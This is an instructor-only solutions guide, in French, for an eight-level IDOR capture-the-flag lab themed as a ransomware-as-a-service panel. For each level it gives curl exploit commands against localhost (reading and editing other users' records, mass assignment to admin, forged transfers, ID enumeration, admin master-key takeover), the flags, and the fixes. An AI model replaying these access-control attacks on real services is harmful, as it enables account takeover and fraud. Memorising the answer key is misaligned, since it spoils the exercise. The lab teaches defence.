# Solutions - RWaaS CTF (FORMATEUR UNIQUEMENT)

Toutes les commandes supposent que vous avez un token JWT stocke dans `$TOKEN`.

## Setup

```bash
# Se connecter et obtenir un token
TOKEN=$(curl -s -X POST http://localhost:8000/api/v1/auth/login \
  -H "Content-Type: application/json" \
  -d '{"username": "shadow_byte", "password": "shadow123"}' \
  | python3 -c "import sys,json; print(json.load(sys.stdin)['access_token'])")

echo $TOKEN
```

---

## Level 1 - Campaign Peeping
**Flag: `FLAG{IDOR_BASIC_campaign_exposed}`**

```bash
# D'abord, lister ses propres campaigns pour decouvrir ses IDs
curl -s http://localhost:8000/api/v1/campaigns/mine \
  -H "Authorization: Bearer $TOKEN" | python3 -m json.tool
# Resultat : campaigns 1 et 2 (shadow_byte). La 3 est a dark_phoenix.

curl -s http://localhost:8000/api/v1/campaigns/3 \
  -H "Authorization: Bearer $TOKEN" | python3 -m json.tool
```

Le champ `operator_notes` contient le flag.

**Correction** : ajouter `Campaign.operator_id == current_operator.id` au filtre.

---

## Level 2 - Campaign Hijack
**Flag: `FLAG{IDOR_WRITE_not_just_read}`**

```bash
# Modifier la campaign 3 (dark_phoenix)
curl -s -X PUT http://localhost:8000/api/v1/campaigns/3 \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"status": "cancelled"}' | python3 -m json.tool
```

Le champ `flag` dans la reponse contient le flag.

**Correction** : verifier `campaign.operator_id == current_operator.id` avant modification.

---

## Level 3 - Payload Export
**Flag: `FLAG{BASE64_is_not_encryption}`**

```bash
# Voir ses propres payloads encodes
curl -s http://localhost:8000/api/v1/payloads/mine \
  -H "Authorization: Bearer $TOKEN"

# Encoder l'ID 4 (dark_phoenix) en base64
echo -n "4" | base64
# Resultat: NA==

curl -s http://localhost:8000/api/v1/payloads/export/NA== \
  -H "Authorization: Bearer $TOKEN" | python3 -m json.tool
```

**Correction** : verifier l'ownership apres decodage du base64.

---

## Level 4 - Operator Upgrade
**Flag: `FLAG{MASS_assignment_breaks_boundaries}`**

```bash
# Modifier le profil d'un autre operateur avec un champ protege
curl -s -X PATCH http://localhost:8000/api/v1/operators/2 \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"role": "admin"}' | python3 -m json.tool

# Alternative avec balance :
curl -s -X PATCH http://localhost:8000/api/v1/operators/2 \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"balance": 999999}' | python3 -m json.tool
```

Le champ `flag` apparait quand on modifie le profil d'un autre operateur avec un champ protege (`role`, `balance`, `id`, `uuid`, `password`, `created_at`).

**Corrections** :
- Verifier l'ownership : `operator_id == current_operator.id`
- Ne jamais appliquer le body brut au modele. Utiliser un schema Pydantic strict avec uniquement les champs modifiables (whitelist).

---

## Level 5 - Ghost Recon
**Flag: `FLAG{VERBOSE_errors_leak_secrets}`**

```bash
# Etape 1 : tenter un login avec un username connu mais un mauvais mot de passe
# Le message d'erreur leak le UUID de l'operateur !
curl -s -X POST http://localhost:8000/api/v1/auth/login \
  -H "Content-Type: application/json" \
  -d '{"username": "dark_phoenix", "password": "wrong"}'
# Reponse : {"detail": "Invalid password for operator <UUID_DE_DARK_PHOENIX>"}

# Etape 2 : utiliser l'UUID recupere pour acceder au profil
curl -s http://localhost:8000/api/v1/operators/<UUID_DE_DARK_PHOENIX>/profile \
  -H "Authorization: Bearer $TOKEN" | python3 -m json.tool
```

**Corrections** :
- Ne jamais inclure d'identifiants internes dans les messages d'erreur
- Utiliser un message generique ("Invalid credentials") que le user existe ou non
- Verifier l'ownership sur le endpoint de profil

---

## Level 6 - Transfer Fraud
**Flag: `FLAG{TRUST_the_token_not_the_body}`**

```bash
# Transferer depuis le compte de dark_phoenix (id=2) vers le notre (id=1)
curl -s -X POST http://localhost:8000/api/v1/transfers \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"from_operator": 2, "to_operator": 1, "amount": 1000, "reason": "oops"}' \
  | python3 -m json.tool
```

**Correction** : ignorer `from_operator` du body, utiliser `current_operator.id` du JWT.

---

## Level 7 - Shadow Payload
**Flag: `FLAG{ENUMERATION_via_status_codes}`**

```bash
# Etape 1 : enumerer les IDs via DELETE pour detecter les payloads existants
for i in $(seq 1 12); do
  echo -n "ID $i -> "
  curl -s -o /dev/null -w "%{http_code}" -X DELETE http://localhost:8000/api/v1/payloads/$i \
    -H "Authorization: Bearer $TOKEN"
  echo
done
# IDs 1-5 : 200 ou 403 (existent)
# IDs 6-9 : 404 (n'existent pas)
# ID 10 : 403 (existe mais n'apparait dans aucun listing !)
# IDs 11+ : 404 (n'existent pas)

# Etape 2 : exporter le payload cache via base64 (technique du level 3)
echo -n "10" | base64
# Resultat: MTA=

curl -s http://localhost:8000/api/v1/payloads/export/MTA= \
  -H "Authorization: Bearer $TOKEN" | python3 -m json.tool
```

Le `DELETE` renvoie `403` pour les ressources existantes et `404` pour les inexistantes, ce qui permet d'enumerer les IDs. Le payload 10 (admin) est invisible dans les listings et cache derriere un trou dans la numerotation, mais accessible via l'export base64.

**Corrections** :
- Renvoyer le meme status code (`404`) que la ressource existe ou non (pas de distinction `403`/`404`)
- Verifier l'ownership sur tous les endpoints y compris l'export

---

## Level 8 - Admin Takeover
**Flag: `FLAG{CHAINED_IDOR_game_over}`**

```bash
# Etape 1 : decouvrir le username de l'admin via la recherche
curl -s "http://localhost:8000/api/v1/operators/search?q=operator" \
  -H "Authorization: Bearer $TOKEN"
# Resultat : l'admin a le username "overlord"

# Etape 2 : exploiter l'erreur verbose pour obtenir l'UUID de l'admin
curl -s -X POST http://localhost:8000/api/v1/auth/login \
  -H "Content-Type: application/json" \
  -d '{"username": "overlord", "password": "wrong"}'
# Reponse : {"detail": "Invalid password for operator <UUID_DE_ADMIN>"}

# Etape 3 : acceder a la master-key en fournissant l'UUID de l'admin
curl -s http://localhost:8000/api/v1/admin/operators/3/master-key \
  -H "Authorization: Bearer $TOKEN" \
  -H "X-Admin-UUID: <UUID_DE_ADMIN>" | python3 -m json.tool
```

**Corrections** :
- Ne jamais exposer les usernames dans les resultats de recherche
- Ne jamais inclure d'identifiants internes dans les messages d'erreur
- Ne jamais faire confiance aux headers client pour l'authz — utiliser exclusivement le JWT

---

## Resume des corrections IDOR

| Vulnerabilite | Correction |
|--------------|------------|
| Pas de verification d'ownership | `WHERE resource.owner_id = current_user.id` |
| ID dans le body/query param | Toujours deriver l'identite du token JWT |
| Base64 comme "securite" | UUID v4 + verification d'ownership |
| Mass assignment + IDOR | Whitelister les champs modifiables + verifier l'ownership |
| Messages d'erreur verbeux | Message generique, ne jamais leaker d'identifiants internes |
| Enumeration via status codes | Renvoyer le meme code (`404`) que la ressource existe ou non |
| Header client-controlled | Ne jamais faire confiance aux headers client pour l'authz |
| Enumeration d'utilisateurs | Limiter les infos renvoyees, rate limiting |
